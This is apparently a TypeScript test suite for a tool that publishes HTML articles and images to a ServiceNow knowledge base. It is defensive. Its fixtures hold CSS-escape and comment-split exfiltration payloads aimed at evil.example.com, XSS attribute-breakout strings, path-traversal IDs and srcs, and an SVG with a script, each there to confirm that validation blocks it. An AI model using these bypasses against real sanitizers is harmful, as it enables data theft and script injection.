        // holds no url()/@import/expression/-moz-binding/behavior: construct, so it
        // must not be mistaken for a CSS-exfiltration payload.
        const html = '<html><body><div class="page-break" style="page-break-after: always;"></div></body></html>';
        assert.doesNotThrow(() => htmlValidate.validateHtmlContent(html, false));
    });

    // -----------------------------------------------------------------------
    // #587: CSS-escape / comment-split bypass of DANGEROUS_CSS_PATTERN
    // -----------------------------------------------------------------------
    // The browser's CSS tokenizer decodes escapes and discards comments before a
    // url()/@import token exists, so a raw-text match on the author's bytes is
    // trivially dodged: `\75rl(` tokenizes to url(, `@\69mport` to @import. The
    // gate now checks via cssHasDangerousConstruct, which runs the blocklist the
    // way a browser lexes CSS — real comments stripped from the raw bytes FIRST,
    // then that same text escape-decoded — and blocks if either form matches.
    // That comment-first order also blocks a literal url(evil) wrapped in ESCAPED
    // comment delimiters (\2f\2a ... \2a\2f): decoding those into real comment
    // delimiters and then deleting the span would erase a fetch a browser (which
    // sees no comment there) performs — the #587 follow-up bypass. `BS` is a
    // single literal backslash, built without JS-string-escape ambiguity.

    const BS = '\\';

    const styleContentBypassCases: Array<[string, string]> = [
        ['a hex-escaped url (\\75rl)', `<style>b{background:${BS}75rl(https://evil.example.com/x)}</style>`],
        ['a hex-escaped @import (@\\69mport)', `<style>@${BS}69mport "https://evil.example.com/x.css";</style>`],
        ['an uppercase/mixed-case hex escape (\\55RL)', `<style>b{background:${BS}55RL(https://evil.example.com/x)}</style>`],
        ['a whitespace-terminated hex escape (\\75 rl)', `<style>b{background:${BS}75 rl(https://evil.example.com/x)}</style>`],
        ['literal-char escapes (\\u\\r\\l)', `<style>b{background:${BS}u${BS}r${BS}l(https://evil.example.com/x)}</style>`],
        ['a comment splitting url from its ( (url/* */()', '<style>b{background:url/* x */(https://evil.example.com/x)}</style>'],
        ['a comment splitting @import (@im/* */port)', '<style>@im/* */port "https://evil.example.com/x.css";</style>'],
        ['a literal url wrapped in escaped comment delimiters (\\2f\\2a...\\2a\\2f)', `<style>b{background:${BS}2f${BS}2a url(https://evil.example.com/x) ${BS}2a${BS}2f}</style>`],
    ];
    for (const [label, html] of styleContentBypassCases) {
        it(`throws on <style> content using ${label} (#587)`, () => {
            assert.throws(
                () => htmlValidate.validateHtmlContent(html, false),
                /url\(\.\.\.\).*not allowed|DangerousStyleContentNotAllowed/,
                `expected a throw for <style>: ${label}`,
            );
        });
    }

    const styleAttrBypassCases: Array<[string, string]> = [
        ['a hex-escaped url (\\75rl)', `<div style="background:${BS}75rl(https://evil.example.com/x)">x</div>`],
        ['an uppercase/mixed-case hex escape (\\55RL)', `<div style="background:${BS}55RL(https://evil.example.com/x)">x</div>`],
        ['a whitespace-terminated hex escape (\\75 rl)', `<div style="background:${BS}75 rl(https://evil.example.com/x)">x</div>`],
        ['literal-char escapes (\\u\\r\\l)', `<div style="background:${BS}u${BS}r${BS}l(https://evil.example.com/x)">x</div>`],
        ['a comment splitting url from its ( (url/* */()', '<div style="background:url/* x */(https://evil.example.com/x)">x</div>'],
        ['a literal url wrapped in escaped comment delimiters (\\2f\\2a...\\2a\\2f)', `<div style="background:${BS}2f${BS}2a url(https://evil.example.com/x) ${BS}2a${BS}2f">x</div>`],
    ];
    for (const [label, html] of styleAttrBypassCases) {
        it(`throws on an inline style attribute using ${label} (#587)`, () => {
            assert.throws(
                () => htmlValidate.validateHtmlContent(html, false),
                /inline style attribute containing url\(\.\.\.\)|DangerousStyleAttributeNotAllowed/,
                `expected a throw for inline style: ${label}`,
            );
        });
    }

    it('still throws on an escaped-url <style> bypass when force=true (#587: not a force-bypassable heuristic)', () => {
        assert.throws(
            () => htmlValidate.validateHtmlContent(`<style>b{background:${BS}75rl(https://evil.example.com/x)}</style>`, true),
            /url\(\.\.\.\).*not allowed|DangerousStyleContentNotAllowed/,
        );
    });

    it('does NOT false-positive on legitimate escaped CSS that forms no fetch, e.g. content:"\\201C" (#587: why decode, not reject-all-backslashes)', () => {
        // Rationale for choosing decode-escapes over reject-any-backslash: a
        // hand-authored htmlFile may legitimately carry escaped CSS (typographic
        // content:"\201C", an icon-font content:"\f001"). Those decode to ordinary
        // characters that match nothing in the blocklist, so the gate must pass
        // them; a blanket backslash rejection would break such valid articles.
        const html = `<html><head><style>p::before{content:"${BS}201C"}</style></head><body><p>hi</p></body></html>`;
        assert.doesNotThrow(() => htmlValidate.validateHtmlContent(html, false));
    });

    it('does NOT false-positive on a benign CSS comment in <style> after comment-stripping (#587)', () => {
        const html = '<html><head><style>/* theme */ body{color:#333;padding:20px}</style></head><body><p>hi</p></body></html>';
        assert.doesNotThrow(() => htmlValidate.validateHtmlContent(html, false));
    });
});

// ===========================================================================
// htmlValidate.readHtmlFile — size cap before read (#677)
// ===========================================================================
describe('htmlValidate.readHtmlFile', () => {
    it('reads a normal file', () => {
        const dir = fs.mkdtempSync(nodePath.join(os.tmpdir(), 'html-read-'));
        const p = nodePath.join(dir, 'a.html');
        fs.writeFileSync(p, '<html><body>hi</body></html>');
        assert.strictEqual(htmlValidate.readHtmlFile(p), '<html><body>hi</body></html>');
    });

    it('throws when the file does not exist', () => {
        assert.throws(
            () => htmlValidate.readHtmlFile('/does/not/exist.html'),
            /not found|HtmlFileNotFound/,
        );
    });

    it('refuses to read a file larger than MAX_HTML_FILE_BYTES, without buffering it into memory (#677)', () => {
        const dir = fs.mkdtempSync(nodePath.join(os.tmpdir(), 'html-huge-'));
        const p = nodePath.join(dir, 'huge.html');
        // A sparse file just over the cap: ftruncate sets the reported size
        // without allocating real disk blocks for the unwritten region.
        const fd = fs.openSync(p, 'w');
        fs.ftruncateSync(fd, htmlValidate.MAX_HTML_FILE_BYTES + 1);
        fs.closeSync(fd);

        assert.throws(
            () => htmlValidate.readHtmlFile(p),
            /HtmlFileTooLarge|exceeding the .* limit/,
        );
    });
});

// ===========================================================================
// #587: cssHasDangerousConstruct two-pass contract (PublishKbArticle copy)
// ===========================================================================
describe('cssHasDangerousConstruct (#587)', () => {
    const BS = '\\';
    // The #587 follow-up bypass: decode-then-strip would decode \2f\2a ... \2a\2f
    // into CSS comment delimiters and DELETE the live url(evil) between them,
    // passing the gate; a real browser sees no comment there and fetches evil.
    // The comment-first two-pass order catches the literal url( in the raw text.
    it('blocks a literal url() wrapped in escaped comment delimiters (\\2f\\2a ... \\2a\\2f)', () => {
        assert.strictEqual(cssHasDangerousConstruct(`${BS}2f${BS}2a url(https://evil.example.com/x) ${BS}2a${BS}2f`), true);
    });
    it('blocks a hex escape so \\75rl( reads as url(', () => {
        assert.strictEqual(cssHasDangerousConstruct(`${BS}75rl(`), true);
    });
    it('blocks @\\69mport (decodes to @import)', () => {
        assert.strictEqual(cssHasDangerousConstruct(`@${BS}69mport`), true);
    });
    it('blocks the whitespace-terminated hex escape (\\75 rl -> url)', () => {
        assert.strictEqual(cssHasDangerousConstruct(`${BS}75 rl(`), true);
    });
    it('blocks uppercase/mixed-case and multi-escape forms (\\55RL, \\75\\72\\6C)', () => {
        assert.strictEqual(cssHasDangerousConstruct(`${BS}55RL(`), true);
        assert.strictEqual(cssHasDangerousConstruct(`${BS}75${BS}72${BS}6C(`), true);
    });
    it('blocks the literal-char escape form (\\u\\r\\l -> url)', () => {
        assert.strictEqual(cssHasDangerousConstruct(`${BS}u${BS}r${BS}l(`), true);
    });
    it('blocks a real comment splitting the token (url/* */( , @im/* */port)', () => {
        assert.strictEqual(cssHasDangerousConstruct('url/* x */(https://evil.example.com/x)'), true);
        assert.strictEqual(cssHasDangerousConstruct('@im/* */port "x"'), true);
    });
    it('allows benign escaped content that forms no fetch (content:"\\201C")', () => {
        assert.strictEqual(cssHasDangerousConstruct(`content:"${BS}201C"`), false);
    });
    it('allows benign CSS with a real comment and no fetch construct', () => {
        assert.strictEqual(cssHasDangerousConstruct('/* theme */ body{color:#333;padding:20px}'), false);
    });
});

// ===========================================================================
// dry-run report
// ===========================================================================
describe('formatDryRunReport', () => {
    it('reports a CREATE plan with content size', () => {
        const plan: DryRunPlan = {
            action: 'create',
            instance: 'acme',
            kbId: 'kb123',
            title: 'My Module',
            author: 'jdoe',
            workflowState: 'draft',
            contentBytes: 2048,
        };
        const report = formatDryRunReport(plan);
        assert.ok(report.includes('DRY RUN'));
        assert.ok(report.includes('CREATE new article'));
        assert.ok(report.includes('Instance:          acme'));
        assert.ok(report.includes('(new)'));
        assert.ok(report.includes('2048 bytes'));
        assert.ok(report.includes('-> draft'));
        assert.ok(report.includes('No write was performed'));
    });

    it('reports an UPDATE plan with current state and target sys_id', () => {
        const plan: DryRunPlan = {
            action: 'update',
            instance: 'acme',
            articleId: 'art_99',
            currentWorkflowState: 'draft',
            title: 'Updated',
            workflowState: 'published',
            contentBytes: 100,
        };
        const report = formatDryRunReport(plan);
        assert.ok(report.includes('UPDATE existing article'));
        assert.ok(report.includes('Target article:    art_99'));
        assert.ok(report.includes('Current state:     draft'));
        assert.ok(report.includes('-> published'));
    });

    it('reports a workflow-only plan', () => {
        const plan: DryRunPlan = {
            action: 'workflow-only',
            instance: 'acme',
            articleId: 'art_5',
            currentWorkflowState: 'draft',
            workflowState: 'published',
        };
        const report = formatDryRunReport(plan);
        assert.ok(report.includes('CHANGE workflow state only'));
        assert.ok(report.includes('Body content:      (none'));
    });

    it('shows source-key match status', () => {
        const matched = formatDryRunReport({
            action: 'update', instance: 'a', articleId: 'x',
            workflowState: 'draft', sourceKey: 'my-key', sourceKeyMatched: true,
        });
        assert.ok(matched.includes('my-key (matched existing article x)'));

        const unmatched = formatDryRunReport({
            action: 'create', instance: 'a',
            workflowState: 'draft', sourceKey: 'my-key', sourceKeyMatched: false,
        });
        assert.ok(unmatched.includes('no existing match (would create)'));
    });

    it('notes category auto-create is skipped in dry run', () => {
        const report = formatDryRunReport({
            action: 'create', instance: 'a', kbId: 'k',
            category: 'Terraform Modules', subcategory: 'AWS', workflowState: 'draft',
        });
        assert.ok(report.includes('Terraform Modules > AWS'));
        assert.ok(report.includes('skipped in dry run'));
    });
});

// ===========================================================================
// image-rewrite (pure logic)
// ===========================================================================
describe('image-rewrite', () => {
    const baseDir = '/repo';

    it('extracts relative <img> srcs and resolves them against the base dir', () => {
        const html = '<p><img src="./images/diagram.png"> and <img src="logo.svg"></p>';
        const refs = extractLocalImageRefs(html, baseDir);
        assert.strictEqual(refs.length, 2);
        assert.strictEqual(refs[0].fileName, 'diagram.png');
        assert.strictEqual(refs[0].absPath, nodePath.resolve(baseDir, 'images/diagram.png'));
        assert.strictEqual(refs[1].fileName, 'logo.svg');
    });

    it('skips external, protocol-relative, and data: srcs', () => {
        const html =
            '<img src="https://x.com/a.png"><img src="//cdn/b.png">' +
            '<img src="data:image/png;base64,AAAA"><img src="#anchor">';
        assert.deepStrictEqual(extractLocalImageRefs(html, baseDir), []);
    });

    it('de-duplicates repeated srcs', () => {
        const html = '<img src="a.png"><img src="a.png">';
        assert.strictEqual(extractLocalImageRefs(html, baseDir).length, 1);
    });

    it('strips query/fragment when resolving the file path', () => {
        const refs = extractLocalImageRefs('<img src="img/a.png?v=2">', baseDir);
        assert.strictEqual(refs[0].fileName, 'a.png');
        assert.strictEqual(refs[0].absPath, nodePath.resolve(baseDir, 'img/a.png'));
    });

    it('rewrites mapped srcs to sys_attachment.do and leaves unmapped ones', () => {
        const html = '<img src="a.png"><img src="b.png">';
        // sys_ids must be 32-char hex GUIDs (validated at the sink, #606).
        const map = new Map<string, string>([['a.png', 'deadbeefdeadbeefdeadbeefdeadbeef']]);
        const out = rewriteImageSrcs(html, map);
        // Root-relative (leading slash) — the form ServiceNow's own KB articles use.
        assert.ok(out.includes('src="/sys_attachment.do?sys_id=deadbeefdeadbeefdeadbeefdeadbeef"'));
        assert.ok(out.includes('src="b.png"'), 'unmapped src left unchanged');
    });

    it('returns html unchanged when the map is empty', () => {
        const html = '<img src="a.png">';
        assert.strictEqual(rewriteImageSrcs(html, new Map()), html);
    });

    it('skips a path-traversal src (../) that resolves outside the base dir', () => {
        const warnings: string[] = [];
        const html = '<img src="../outside.png">';
        const refs = extractLocalImageRefs(html, baseDir, (m) => warnings.push(m));
        assert.deepStrictEqual(refs, []);
        assert.ok(warnings.some((w) => w.includes('outside the image base directory') || w.includes('ImageSrcOutsideBaseDir')), `expected a warning; got: ${warnings}`);
    });

    it('skips a URL-encoded path-traversal src (..%2f) that resolves outside the base dir', () => {
        const warnings: string[] = [];
        const html = '<img src="..%2f..%2foutside.png">';
        const refs = extractLocalImageRefs(html, baseDir, (m) => warnings.push(m));
        assert.deepStrictEqual(refs, []);
        assert.ok(warnings.length > 0, 'expected a warning to be logged');
    });

    it('still includes an in-bounds nested src alongside a rejected traversal src', () => {
        const html = '<img src="sub/img.png"><img src="../outside.png">';
        const refs = extractLocalImageRefs(html, baseDir, () => { });
        assert.strictEqual(refs.length, 1);
        assert.strictEqual(refs[0].fileName, 'img.png');
        assert.strictEqual(refs[0].absPath, nodePath.resolve(baseDir, 'sub/img.png'));
    });

    it('rejects a src that only stays inside imageBaseDir lexically, via a symlink (#123)', () => {
        const root = fs.mkdtempSync(nodePath.join(os.tmpdir(), 'pkb-image-symlink-'));
        const realBaseDir = nodePath.join(root, 'work');
        const outside = nodePath.join(root, 'outside');
        fs.mkdirSync(realBaseDir);
        fs.mkdirSync(outside);
        fs.writeFileSync(nodePath.join(outside, 'secret.png'), 'not-a-real-png');
        fs.symlinkSync(outside, nodePath.join(realBaseDir, 'link'), 'junction');
        const warnings: string[] = [];
        const html = '<img src="link/secret.png">';
        const refs = extractLocalImageRefs(html, realBaseDir, (m) => warnings.push(m));
        assert.deepStrictEqual(refs, [], 'the symlink-escaping src must be rejected');
        assert.ok(warnings.some((w) => w.includes('outside the image base directory') || w.includes('ImageSrcOutsideBaseDir')), `expected a warning; got: ${warnings}`);
    });

    // -----------------------------------------------------------------------
    // #605: malformed percent-encoding must not abort the whole publish
    // -----------------------------------------------------------------------

    it('#605: skips an <img src> with a malformed percent-encoding instead of throwing', () => {
        const warnings: string[] = [];
        const refs = extractLocalImageRefs('<img src="bad%">', baseDir, (m) => warnings.push(m));
        assert.deepStrictEqual(refs, [], 'the undecodable src is skipped');
        assert.ok(
            warnings.some((w) => w.includes('malformed percent-encoding') || w.includes('ImageSrcMalformedEncoding')),
            `expected a decode-failure warning; got: ${warnings}`,
        );
    });

    it('#605: does not throw on a bare "%" src (regression for the unguarded decodeURIComponent)', () => {
        assert.doesNotThrow(() => extractLocalImageRefs('<img src="bad%">', baseDir, () => { }));
    });

    it('#605: skips an invalid %ZZ escape but keeps a valid sibling src', () => {
        const warnings: string[] = [];
        const refs = extractLocalImageRefs('<img src="%ZZ.png"><img src="ok.png">', baseDir, (m) => warnings.push(m));
        assert.strictEqual(refs.length, 1, `only the valid src should survive; got: ${JSON.stringify(refs)}`);
        assert.strictEqual(refs[0].fileName, 'ok.png');
        assert.ok(warnings.length >= 1, 'expected a warning for the undecodable src');
    });

    // -----------------------------------------------------------------------
    // #606: attachment sys_id charset validation at the interpolation sink
    // -----------------------------------------------------------------------

    it('#606: throws when a mapped sys_id is not a 32-char hex GUID (attribute-breakout guard)', () => {
        const hostile = new Map<string, string>([['a.png', '"><img src=x onerror=alert(1)>']]);
        assert.throws(
            () => rewriteImageSrcs('<img src="a.png">', hostile),
            /not a 32-character hex GUID|AttachmentSysIdInvalid/,
        );
    });

    it('#606: throws on short, long, and non-hex sys_ids', () => {
        const bad = [
            'att123',
            'deadbeef',
            'g'.repeat(32),
            'deadbeefdeadbeefdeadbeefdeadbee',    // 31 chars
            'deadbeefdeadbeefdeadbeefdeadbeeff',  // 33 chars
        ];
        for (const id of bad) {
            assert.throws(
                () => rewriteImageSrcs('<img src="a.png">', new Map([['a.png', id]])),
                /not a 32-character hex GUID|AttachmentSysIdInvalid/,
                `expected a throw for sys_id '${id}' (len ${id.length})`,
            );
        }
    });

    it('#606: accepts a valid 32-char hex sys_id in either case', () => {
        const lower = rewriteImageSrcs('<img src="a.png">', new Map([['a.png', 'abcdef0123456789abcdef0123456789']]));
        assert.ok(lower.includes('sys_id=abcdef0123456789abcdef0123456789'));
        const upper = rewriteImageSrcs('<img src="a.png">', new Map([['a.png', 'ABCDEF0123456789ABCDEF0123456789']]));
        assert.ok(upper.includes('sys_id=ABCDEF0123456789ABCDEF0123456789'));
    });
});

// ===========================================================================
// attachments — helpers
// ===========================================================================
describe('attachments helpers', () => {
    it('maps file extensions to content types', () => {
        assert.strictEqual(contentTypeFor('a.png'), 'image/png');
        assert.strictEqual(contentTypeFor('a.JPG'), 'image/jpeg');
        // SVG is not an attachable type (#1106): the allowlist no longer knows it,
        // and the upload loop refuses it by extension before reading the file.
        assert.strictEqual(contentTypeFor('a.svg'), 'application/octet-stream');
        assert.strictEqual(contentTypeFor('a.unknown'), 'application/octet-stream');
    });

    it('refuses SVG by extension, case-insensitively, and nothing else in the allowlist (#1106)', () => {
        for (const name of ['logo.svg', 'LOGO.SVG', 'dir/x.svgz', 'a.b.svg']) {
            assert.strictEqual(isRefusedImageType(name), true, name);
        }
        for (const name of ['a.png', 'a.jpg', 'a.jpeg', 'a.gif', 'a.webp', 'a.bmp', 'svg.png', 'a.svg.png']) {
            assert.strictEqual(isRefusedImageType(name), false, name);
        }
    });

    it('computes a sha256 of file bytes', () => {
        const dir = fs.mkdtempSync(nodePath.join(os.tmpdir(), 'att-test-'));
        const p = nodePath.join(dir, 'x.bin');
        fs.writeFileSync(p, Buffer.from('hello'));
        // sha256("hello")
        assert.strictEqual(
            fileSha256(p),
            '2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824',
        );
    });
});

// ===========================================================================
// attachments — response-shape validation + retry hardening (#561)
// ===========================================================================
describe('listArticleAttachments / uploadAttachment response hardening (#561)', () => {
    let tmpFile: string;

    before(() => {
        const dir = fs.mkdtempSync(nodePath.join(os.tmpdir(), 'att-hard-'));
        tmpFile = nodePath.join(dir, 'pic.png');
        fs.writeFileSync(tmpFile, Buffer.from('PNGDATA'));
    });

    it('listArticleAttachments retries a transient 5xx then returns the listed attachments', async () => {
        nock(BASE_URL)
            .get('/api/now/attachment')
            .query(true)
            .reply(503, { error: 'busy' })
            .get('/api/now/attachment')
            .query(true)
            .reply(200, { result: [{ sys_id: 'a11a11a11a11a11a11a11a11a11a11a1', file_name: 'pic.png' }] });

        const result = await listArticleAttachments(INSTANCE, HEADERS, 'art1');
        assert.strictEqual(result.length, 1);
        assert.strictEqual(result[0].sys_id, 'a11a11a11a11a11a11a11a11a11a11a1');
    });

    it('listArticleAttachments throws a clear diagnostic when "result" is not an array (2xx non-JSON body fallback)', async () => {
        // servicenow-http.ts defaults a 2xx body that fails JSON.parse to {} --
        // the previous `(response.data.result || [])` cast let that flow through
        // as {} and crash the caller's .find() with a bare TypeError.
        nock(BASE_URL).get('/api/now/attachment').query(true).reply(200, 'not json');

        await assert.rejects(
            () => listArticleAttachments(INSTANCE, HEADERS, 'art1'),
            /did not return an array|AttachmentListNotArray/,
        );
    });

    it('uploadAttachment throws a clear diagnostic when the response carries no string sys_id', async () => {
        nock(BASE_URL)
            .post('/api/now/attachment/file')
            .query(true)
            .reply(201, { result: {} });

        await assert.rejects(
            () => uploadAttachment(INSTANCE, HEADERS, 'art1', fs.readFileSync(tmpFile), 'pic.png', 'image/png'),
            /did not return a sys_id|AttachmentUploadNoSysId/,
        );
    });

    // -----------------------------------------------------------------------
    // security: trust-boundary validation at the parse point (#606 follow-up)
    // -----------------------------------------------------------------------

    it('security: listArticleAttachments rejects a hostile (path-traversal) sys_id in the response', async () => {
        nock(BASE_URL)
            .get('/api/now/attachment')
            .query(true)
            .reply(200, { result: [{ sys_id: 'x/../table/kb_knowledge/deadbeefdeadbeefdeadbeefdeadbeef', file_name: 'pic.png' }] });

        await assert.rejects(
            () => listArticleAttachments(INSTANCE, HEADERS, 'art1'),
            /not a 32-character hex GUID|AttachmentSysIdInvalid/,
        );
    });

    it('security: uploadAttachment rejects a hostile (non-hex) sys_id in the response', async () => {
        nock(BASE_URL)
            .post('/api/now/attachment/file')
            .query(true)
            .reply(201, { result: { sys_id: '"><img src=x onerror=alert(1)>' } });

        await assert.rejects(
            () => uploadAttachment(INSTANCE, HEADERS, 'art1', fs.readFileSync(tmpFile), 'pic.png', 'image/png'),
            /not a 32-character hex GUID|AttachmentSysIdInvalid/,
        );
    });
});

// ===========================================================================
// deleteAttachment — URL construction (real implementation, nock-mocked HTTP)
// ===========================================================================
describe('deleteAttachment', () => {
    it('sends a DELETE to the attachment id path segment', async () => {
        const scope = nock(BASE_URL).delete('/api/now/attachment/abcdef0123456789abcdef0123456789').reply(204);
        await deleteAttachment(INSTANCE, HEADERS, 'abcdef0123456789abcdef0123456789');
        assert.strictEqual(scope.isDone(), true);
    });

    it('security: encodeURIComponent-encodes the attachment id in the DELETE URL path (defense-in-depth, #606 follow-up)', async () => {
        // deleteAttachment does not itself re-validate sys_id shape (its callers
        // -- listArticleAttachments and uploadAttachment -- already validate at
        // the parse boundary before a value can ever reach here); encodeURIComponent
        // here is a second, independent layer -- even if an invalid value somehow
        // reached this call, it could not path-traverse the DELETE onto a
        // different table/record via an unencoded '/'.
        const scope = nock(BASE_URL)
            .delete('/api/now/attachment/x%2F..%2Ftable%2Fkb_knowledge%2Fvictim')
            .reply(204);
        await deleteAttachment(INSTANCE, HEADERS, 'x/../table/kb_knowledge/victim');
        assert.strictEqual(scope.isDone(), true, 'expected the id to be percent-encoded in the request path, not path-traversed');
    });
});

// ===========================================================================
// attachments — syncImageAttachment (nock-mocked)
// ===========================================================================
describe('syncImageAttachment', () => {
    let tmpFile: string;
    let tmpHash: string;

    before(() => {
        const dir = fs.mkdtempSync(nodePath.join(os.tmpdir(), 'att-sync-'));
        tmpFile = nodePath.join(dir, 'pic.png');
        fs.writeFileSync(tmpFile, Buffer.from('PNGDATA'));
        tmpHash = fileSha256(tmpFile);
    });

    it('reuses an existing attachment when the hash matches (no upload)', async () => {
        // No nock interceptors registered → any HTTP call would throw (netConnect disabled).
        const id = await syncImageAttachment(
            INSTANCE, HEADERS, 'art1', tmpFile, 'pic.png',
            [{ sys_id: 'existing_att', file_name: 'pic.png', hash: tmpHash }],
        );
        assert.strictEqual(id, 'existing_att');
    });

    it('deletes and re-uploads when the same filename has a different hash', async () => {
        nock(BASE_URL).delete('/api/now/attachment/old_att').reply(204);
        nock(BASE_URL)
            .post('/api/now/attachment/file')
            .query(true)
            .reply(201, { result: { sys_id: 'ea70ea70ea70ea70ea70ea70ea70ea70' } });

        const id = await syncImageAttachment(
            INSTANCE, HEADERS, 'art1', tmpFile, 'pic.png',
            [{ sys_id: 'old_att', file_name: 'pic.png', hash: 'DIFFERENT' }],
        );
        assert.strictEqual(id, 'ea70ea70ea70ea70ea70ea70ea70ea70');
    });

    it('uploads fresh when no existing attachment matches', async () => {
        nock(BASE_URL)
            .post('/api/now/attachment/file')
            .query(true)
            .reply(201, { result: { sys_id: 'fee5fee5fee5fee5fee5fee5fee5fee5' } });

        const id = await syncImageAttachment(
            INSTANCE, HEADERS, 'art1', tmpFile, 'pic.png', [],
        );
        assert.strictEqual(id, 'fee5fee5fee5fee5fee5fee5fee5fee5');
    });

    it('does not delete the old attachment when the replacement upload fails (non-atomic swap, upload-first)', async () => {
        nock(BASE_URL)
            .post('/api/now/attachment/file')
            .query(true)
            .reply(400, { error: { message: 'bad request' } });
        // Registered but must NEVER be triggered -- if syncImageAttachment still
        // deleted before uploading (the old order), this interceptor would be
        // consumed and .isDone() would report true.
        const deleteScope = nock(BASE_URL).delete('/api/now/attachment/old_att').reply(204);

        await assert.rejects(
            () => syncImageAttachment(
                INSTANCE, HEADERS, 'art1', tmpFile, 'pic.png',
                [{ sys_id: 'old_att', file_name: 'pic.png', hash: 'DIFFERENT' }],
            ),
        );
        assert.strictEqual(deleteScope.isDone(), false, 'the old attachment must not be deleted when the upload fails');
    });

    it('refuses to read/upload a local image file larger than MAX_ATTACHMENT_BYTES, without making any HTTP call (#677)', async () => {
        const dir = fs.mkdtempSync(nodePath.join(os.tmpdir(), 'att-huge-'));
        const hugeFile = nodePath.join(dir, 'huge.png');
        // A sparse file just over the cap: ftruncate sets the reported size
        // without allocating real disk blocks for the unwritten region.
        const fd = fs.openSync(hugeFile, 'w');
        fs.ftruncateSync(fd, MAX_ATTACHMENT_BYTES + 1);
        fs.closeSync(fd);

        // No nock interceptors registered -> any HTTP call would throw
        // (netConnect disabled), proving the size guard fires before any
        // network attempt, not just before the local hash/upload reads.
        await assert.rejects(
            () => syncImageAttachment(INSTANCE, HEADERS, 'art1', hugeFile, 'huge.png', []),
            /ImageTooLarge|exceeding the .* attachment size limit/,
        );
    });
});

// ===========================================================================
// attachments — processArticleimages (nock-mocked end-to-end)
// ===========================================================================
describe('processArticleImages', () => {
    let baseDir: string;

    before(() => {
        baseDir = fs.mkdtempSync(nodePath.join(os.tmpdir(), 'att-proc-'));
        fs.mkdirSync(nodePath.join(baseDir, 'images'), { recursive: true });
        fs.writeFileSync(nodePath.join(baseDir, 'images', 'd.png'), Buffer.from('IMG1'));
    });

    it('uploads referenced images and rewrites the body', async () => {
        nock(BASE_URL)
            .get('/api/now/attachment')
            .query(true)
            .reply(200, { result: [] });
        nock(BASE_URL)
            .post('/api/now/attachment/file')
            .query(true)
            .reply(201, { result: { sys_id: 'd0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0' } });

        const html = '<p><img src="./images/d.png"></p>';
        const result = await processArticleImages(
            INSTANCE, HEADERS, 'art1', html, baseDir, false, () => { },
        );
        assert.strictEqual(result.uploaded, 1);
        assert.ok(result.html.includes('src="/sys_attachment.do?sys_id=d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0"'));
        assert.deepStrictEqual(result.missing, []);
    });

    it('skips missing images when failOnMissing is false', async () => {
        nock(BASE_URL).get('/api/now/attachment').query(true).reply(200, { result: [] });

        const html = '<img src="./images/nope.png">';
        const result = await processArticleImages(
            INSTANCE, HEADERS, 'art1', html, baseDir, false, () => { },
        );
        assert.strictEqual(result.uploaded, 0);
        assert.deepStrictEqual(result.missing, ['./images/nope.png']);
        assert.strictEqual(result.html, html, 'missing image src left unchanged');
    });

    it('never uploads an SVG, even when the file exists and failOnMissing is true: refused, warned, src left unchanged (#1106)', async () => {
        fs.writeFileSync(nodePath.join(baseDir, 'images', 'diagram.svg'), '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>');
        // The attachment list is fetched once; an upload POST is NOT mocked, so a
        // regression that uploads the SVG fails here with an unmatched request.
        nock(BASE_URL).get('/api/now/attachment').query(true).reply(200, { result: [] });
        const logged: string[] = [];

        const html = '<p><img src="./images/diagram.svg"></p>';
        const result = await processArticleImages(
            INSTANCE, HEADERS, 'art1', html, baseDir, true, (m) => logged.push(m),
        );
        assert.strictEqual(result.uploaded, 0);
        assert.deepStrictEqual(result.refused, ['./images/diagram.svg']);
        assert.deepStrictEqual(result.missing, []);
        assert.strictEqual(result.html, html, 'refused image src left unchanged');
        assert.ok(logged.some((m) => /ImageTypeRefused|SVG/.test(m)), `a warning must name the refusal: ${logged}`);
    });

    it('throws on missing image when failOnMissing is true', async () => {
        nock(BASE_URL).get('/api/now/attachment').query(true).reply(200, { result: [] });

        await assert.rejects(
            () => processArticleImages(
                INSTANCE, HEADERS, 'art1', '<img src="gone.png">', baseDir, true, () => { },
            ),
            /Image not found|ImageNotFound/,
        );
    });

    it('returns body unchanged when there are no local images', async () => {
        const html = '<p>No images here, just <img src="https://x/y.png"></p>';
        const result = await processArticleImages(
            INSTANCE, HEADERS, 'art1', html, baseDir, false, () => { },
        );
        assert.strictEqual(result.uploaded, 0);
        assert.strictEqual(result.html, html);
    });

    // -----------------------------------------------------------------------
    // #509: mid-loop abort logging + retry
    // -----------------------------------------------------------------------

    it('#509: logs (tasks.warning) which attachments were already uploaded when a later image aborts the loop', async () => {
        fs.writeFileSync(nodePath.join(baseDir, 'images', 'first.png'), Buffer.from('IMG-FIRST'));
        nock(BASE_URL).get('/api/now/attachment').query(true).reply(200, { result: [] });
        nock(BASE_URL)
            .post('/api/now/attachment/file')
            .query(true)
            .reply(201, { result: { sys_id: 'a1f1a1f1a1f1a1f1a1f1a1f1a1f1a1f1' } });

        const html = '<p><img src="./images/first.png"><img src="./images/missing.png"></p>';
        await assert.rejects(
            () => processArticleImages(INSTANCE, HEADERS, 'art1', html, baseDir, /* failOnMissing */ true, () => { }),
            /Image not found|ImageNotFound/,
        );

        assert.strictEqual(capturedWarnings.length, 1, `expected exactly one abort warning: ${capturedWarnings}`);
        assert.ok(
            capturedWarnings[0].includes('first.png'),
            `warning should name the already-uploaded attachment: ${capturedWarnings[0]}`,
        );
        // #1113: name the sys_id too, not just the filename, so an operator can
        // act on the orphaned attachment directly (verify/delete it via the
        // ServiceNow attachment API) without waiting on the next run's re-sync.
        assert.ok(
            capturedWarnings[0].includes('a1f1a1f1a1f1a1f1a1f1a1f1a1f1a1f1'),
            `warning should name the already-uploaded attachment's sys_id: ${capturedWarnings[0]}`,
        );
    });

    it('#509: does not log an abort warning when the loop completes without aborting', async () => {
        nock(BASE_URL).get('/api/now/attachment').query(true).reply(200, { result: [] });
        nock(BASE_URL)
            .post('/api/now/attachment/file')
            .query(true)
            .reply(201, { result: { sys_id: '0a0a0a0a0a0a0a0a0a0a0a0a0a0a0a0a' } });

        const html = '<p><img src="./images/d.png"></p>';
        const result = await processArticleImages(INSTANCE, HEADERS, 'art1', html, baseDir, false, () => { });

        assert.strictEqual(result.uploaded, 1);
        assert.strictEqual(capturedWarnings.length, 0, `expected no abort warning on success: ${capturedWarnings}`);
    });

    it('#509: retries a transient failure on the delete step of a hash-mismatch replace', async () => {
